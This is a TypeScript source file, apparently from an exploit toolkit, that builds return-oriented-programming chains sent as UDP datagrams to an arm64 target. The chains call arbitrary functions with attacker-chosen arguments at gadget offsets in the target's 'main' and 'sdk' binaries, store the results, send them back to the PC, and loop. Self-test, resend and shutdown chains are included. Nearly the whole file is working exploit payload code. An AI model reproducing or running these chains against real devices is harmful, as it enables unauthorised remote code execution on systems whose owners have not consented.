// Datagram B codegen: the PC-authored per-request ROP chain.
import { align8, checkAddr, checkLenRange, concatBytes, packWordsLE, type Word, writeU64LE, zeros } from "./bytes.ts";
import {
  ARENA_SIZE,
  A_REGION_BYTES,
  B_PER_RECORD_BYTES,
  B_REGION_BYTES,
  B_REGION_OFF,
  JWAIT_OFF,
  MAX_COMBINED_BYTES,
  MAX_REQUEST_CALLS_FOR_B,
  MAX_RESPONSE_BYTES,
  OUTPUT_OFFSET,
  OUTPUT_WORST_END_OFF,
  REQUEST_MAGIC,
  RESUME_CTX_BYTES,
  RESUME_CTX_OFF,
} from "./constants.ts";
import { bEntryHeader, bLongjmpTail, bSendtoTailWords, checkNoSideeffectWords, fdMinus } from "./chain-helpers.ts";
import {
  MAIN_G_BR_X6,
  MAIN_G_LDR_X0_X19_38,
  MAIN_G_LDR_X8_SP8,
  MAIN_G_RET,
  MAIN_G_STP_X0_X1,
  SDK_CLOSE_VA,
  SDK_MULTIPOP_VA,
  SDK_PTHREAD_EXIT_VA,
} from "../violet/index.ts";
import { expectedResponseLen, parseRequest } from "./request.ts";

export interface BuiltChain {
  readonly bytes: Uint8Array;
  readonly layout: Readonly<Record<string, unknown>>;
}

function checkRopStack(P: number, main: number, sdk: number): void {
  checkAddr("P", P, 16);
  checkAddr("main", main, 4096);
  checkAddr("sdk", sdk, 4096);
  if (P + ARENA_SIZE > 2 ** 40) {
    throw new RangeError(`arena P+0x${ARENA_SIZE.toString(16)} out of range`);
  }
}

/** Raw B chain: zero A_PAD || b_bytes, bounded by MAX_COMBINED_BYTES. */
function combinedDatagram(bBytes: Uint8Array, what = "B"): Uint8Array {
  const combined = concatBytes(zeros(A_REGION_BYTES), bBytes);
  if (combined.length > MAX_COMBINED_BYTES) {
    throw new RangeError(
      `${what} combined datagram is ${combined.length} B > ${MAX_COMBINED_BYTES} B single-datagram limit; needs Milestone B fragmentation`,
    );
  }
  if (combined.length % 8 !== 0) {
    throw new Error("combined datagram is not 8-byte aligned");
  }
  return combined;
}

/**
 * Author datagram B (the disposable per-request ROP chain) from datagram A.
 *
 * B is entered by WAIT via longjmp(&JB): pc=main+0x396c40, sp=P+B_REGION_OFF.
 * For each request record, one 64-bit-clean call triple stores the result at
 * P+OUTPUT_OFFSET+align8(outputBytes)+i*8, then one SendTo of the exact
 * protocol-2 response, then longjmp(&JWAIT, 1). B size = 208 + 112*count
 * bytes; capped at MAX_REQUEST_CALLS_FOR_B records.
 */
export function buildRequestRop(P: number, main: number, sdk: number, requestBytes: Uint8Array): BuiltChain {
  checkRopStack(P, main, sdk);
  const req = parseRequest(requestBytes);
  if (req.count > MAX_REQUEST_CALLS_FOR_B) {
    throw new RangeError(
      `request count ${req.count} needs ${208 + 112 * req.count} B of B > B_REGION_BYTES ${B_REGION_BYTES} B ` +
        `(max ${MAX_REQUEST_CALLS_FOR_B} records)`,
    );
  }
  const fdMinusVal = fdMinus(P);
  const multipop = sdk + SDK_MULTIPOP_VA;

  let words: Word[] = [];
  if (req.count === 0) {
    // No calls, no SendTo. For G_LDR_X8_SP8 to execute first, word0 must be main+G_LDR_X8_SP8.
    words.push(main + MAIN_G_LDR_X8_SP8, 0, 0, fdMinusVal);
    words.push(...bLongjmpTail(main, P + JWAIT_OFF));
    if (words.length !== 12) throw new Error("internal: stop B must be 12 words");
  } else {
    const outAlign = align8(req.outputBytes);
    const resultBase = P + OUTPUT_OFFSET + outAlign;
    const respLen = expectedResponseLen(req.count, req.outputBytes);
    words.push(...bEntryHeader(sdk, fdMinusVal));
    for (let index = 0; index < req.records.length; index++) {
      const rec = req.records[index]!;
      const resultSlot = resultBase + index * 8;
      // 1) sdk multipop: x0..x3=args, x4..x5=0, x6=fn, x7=0, x29=0, x30=main+G_BR_X6.
      words.push(rec.a0, rec.a1, rec.a2, rec.a3, 0, 0, rec.fn, 0, 0, main + MAIN_G_BR_X6);
      // 2) G_BR_X6 frame: [fn return = stp gadget, x19 = result_slot].
      words.push(main + MAIN_G_STP_X0_X1, resultSlot);
      // 3) G_STP_X0_X1 continuation frame: next multipop, new x19=fd_minus.
      words.push(multipop, fdMinusVal);
    }
    words.push(...bSendtoTailWords(P, main, sdk, respLen));
    if (words.length !== 26 + 14 * req.count) throw new Error("internal: request B word count mismatch");
  }

  checkNoSideeffectWords(main, words, "request B");
  if (words.length * 8 > B_REGION_BYTES) {
    throw new RangeError(
      `request B chain is ${words.length * 8} B, exceeds B region ${B_REGION_BYTES} B ` +
        `(count=${req.count}, max ${MAX_REQUEST_CALLS_FOR_B} records)`,
    );
  }
  if (B_REGION_OFF + words.length * 8 > RESUME_CTX_OFF) {
    throw new RangeError(
      `request B chain ends at P+0x${(B_REGION_OFF + words.length * 8).toString(16)}, ` +
        `overlapping the resident-VM resume context at P+0x${RESUME_CTX_OFF.toString(16)}`,
    );
  }
  const layout = {
    chainBase: P + B_REGION_OFF,
    headerWords: 4,
    recordStride: B_PER_RECORD_BYTES,
    storeGadget: main + MAIN_G_STP_X0_X1,
    outputBytes: req.outputBytes,
    count: req.count,
    words: words.length,
    bytes: words.length * 8,
  };
  return { bytes: packWordsLE(words), layout };
}

/**
 * Build the 0xb0-byte RESUME jmp_buf staged at P+RESUME_CTX_OFF.
 *
 * The resident core's terminal longjmp lands as if protocol-2 record
 * `index` (a call to sdk longjmp) had returned RESIDENT_DONE_VALUE: x19 is
 * that record's result slot, x30 its result-store gadget, and sp the record
 * frame's +0x60.
 */
export function resumeContextBytes(
  P: number,
  main: number,
  chainBase: number,
  headerWords: number,
  index: number,
  resultSlot: number,
  storeGadget: number,
): Uint8Array {
  checkAddr("P", P, 16);
  checkAddr("main", main, 4096);
  checkAddr("chainBase", chainBase, 8);
  checkAddr("resultSlot", resultSlot, 8);
  checkAddr("storeGadget", storeGadget, 4);
  if (!Number.isInteger(headerWords) || headerWords < 0) {
    throw new RangeError(`headerWords must be a non-negative int, got ${headerWords}`);
  }
  if (!Number.isInteger(index) || index < 0) {
    throw new RangeError(`index must be a non-negative int, got ${index}`);
  }
  const frame = chainBase + headerWords * 8 + B_PER_RECORD_BYTES * index;
  const sp = frame + 0x60;
  if (sp % 16 !== 0) {
    throw new RangeError(`resume stack pointer is not 16-aligned: 0x${sp.toString(16)}`);
  }
  if (!(P + 0x80000 <= sp && sp < P + RESUME_CTX_OFF)) {
    throw new RangeError(
      `resume stack pointer 0x${sp.toString(16)} is outside the transport B region ` +
        `[0x${(P + 0x80000).toString(16)}, 0x${(P + RESUME_CTX_OFF).toString(16)})`,
    );
  }
  if (!(P + OUTPUT_OFFSET <= resultSlot && resultSlot < P + OUTPUT_WORST_END_OFF)) {
    throw new RangeError(
      `resume result slot 0x${resultSlot.toString(16)} is outside the response region ` +
        `[0x${(P + OUTPUT_OFFSET).toString(16)}, 0x${(P + OUTPUT_WORST_END_OFF).toString(16)})`,
    );
  }
  const buf = new Uint8Array(RESUME_CTX_BYTES);
  const view = new DataView(buf.buffer);
  writeU64LE(view, 0x00, resultSlot);
  writeU64LE(view, 0x58, storeGadget);
  writeU64LE(view, 0x68, sp);
  return buf;
}

/**
 * Build the ONE per-request datagram: A_PAD(0x200) || B.
 *
 * Raises if the request exceeds 0x200 B (needs Milestone B fragmentation) or
 * the combined datagram exceeds MAX_COMBINED_BYTES=1472 B.
 */
export function buildCombinedDatagram(P: number, main: number, sdk: number, requestBytes: Uint8Array): Uint8Array {
  if (requestBytes.length > A_REGION_BYTES) {
    throw new RangeError(`request is ${requestBytes.length} B > A_REGION_BYTES ${A_REGION_BYTES} B; needs Milestone B fragmentation`);
  }
  // Validate the request packet before padding (also catches bad magic/length).
  parseRequest(requestBytes);
  const b = buildRequestRop(P, main, sdk, requestBytes);
  const combined = concatBytes(requestBytes, zeros(A_REGION_BYTES - requestBytes.length), b.bytes);
  if (combined.length > MAX_COMBINED_BYTES) {
    throw new RangeError(`combined datagram is ${combined.length} B > ${MAX_COMBINED_BYTES} B single-datagram limit; needs Milestone B fragmentation`);
  }
  return combined;
}

export const SELFTEST_FN_RET_OFFSET = MAIN_G_RET; // main+0x160: plain ret returns a0

/**
 * Build a COMBINED one-record self-test datagram (live pre-qualify gate).
 *
 * The single record calls `fn(arg0, 0, 0, 0)` with outputBytes=0; the
 * default fn is main+0x160 (plain ret, returns a0 in x0), so the exact
 * response is the 8-byte little-endian arg0.
 */
export function buildSelftestDatagram(P: number, main: number, sdk: number, arg0: number, fn?: number): Uint8Array {
  checkLenRange("arg0", arg0, 0, Number.MAX_SAFE_INTEGER);
  const theFn = fn ?? main + SELFTEST_FN_RET_OFFSET;
  if (!Number.isInteger(theFn) || theFn <= 0) {
    throw new RangeError(`fn must be a positive int, got ${theFn}`);
  }
  const header = packWordsLE([REQUEST_MAGIC, 1, 0, 0]);
  const record = packWordsLE([theFn, arg0, 0, 0, 0]);
  const request = concatBytes(header, record);
  return buildCombinedDatagram(P, main, sdk, request);
}

/**
 * Build a COMBINED datagram whose B only re-sends the last response.
 *
 * A_PAD is zeros; B does only SendTo(fd, P+OUTPUT_OFFSET, lastRespLen, 0,
 * &pc_sa, 16) then longjmp(&JWAIT, 1). No request record executes; the shim
 * sends this on a response timeout to recover a lost response datagram.
 */
export function buildResendB(P: number, main: number, sdk: number, lastRespLen: number): Uint8Array {
  checkRopStack(P, main, sdk);
  checkLenRange("lastRespLen", lastRespLen, 1, MAX_RESPONSE_BYTES);
  const fdMinusVal = fdMinus(P);
  const words: Word[] = [...bEntryHeader(sdk, fdMinusVal), ...bSendtoTailWords(P, main, sdk, lastRespLen)];
  checkNoSideeffectWords(main, words, "resend B");
  if (words.length !== 26 || words.length * 8 !== 208) throw new Error("internal: resend B must be 26 words");
  return combinedDatagram(packWordsLE(words), "resend");
}

/**
 * Build a COMBINED datagram whose B closes the worker fd and exits.
 *
 * A_PAD is zeros; B calls Close(fd) then pthread_exit(0) so the resident
 * worker thread + socket are reclaimed at session end. P (1 MiB arena) is
 * intentionally NOT freed: the chain runs inside P, so freeing P from here
 * would unmap its own stack. P leaks until reboot.
 */
export function buildShutdownB(P: number, main: number, sdk: number): Uint8Array {
  checkRopStack(P, main, sdk);
  const fdMinusVal = fdMinus(P);
  const multipop = sdk + SDK_MULTIPOP_VA;
  const closeFn = sdk + SDK_CLOSE_VA;
  const exitFn = sdk + SDK_PTHREAD_EXIT_VA;
  const words: Word[] = [...bEntryHeader(sdk, fdMinusVal)];
  // Close(fd): multipop loads fn into x6, x30=G_LDR_X0_X19_38; G_BR_X6 returns
  // into the next multipop after Close.
  words.push(0, 0, 0, 0, 0, 0, closeFn, 0, 0, main + MAIN_G_LDR_X0_X19_38, main + MAIN_G_BR_X6, fdMinusVal, multipop, 0);
  // pthread_exit(0): x0=0, x6=exit_fn, x30=G_BR_X6; its frame is never returned to.
  words.push(0, 0, 0, 0, 0, 0, exitFn, 0, 0, main + MAIN_G_BR_X6, 0, 0);
  checkNoSideeffectWords(main, words, "shutdown B");
  if (words.length !== 30 || words.length * 8 !== 240) throw new Error("internal: shutdown B must be 30 words");
  return combinedDatagram(packWordsLE(words), "shutdown");
}
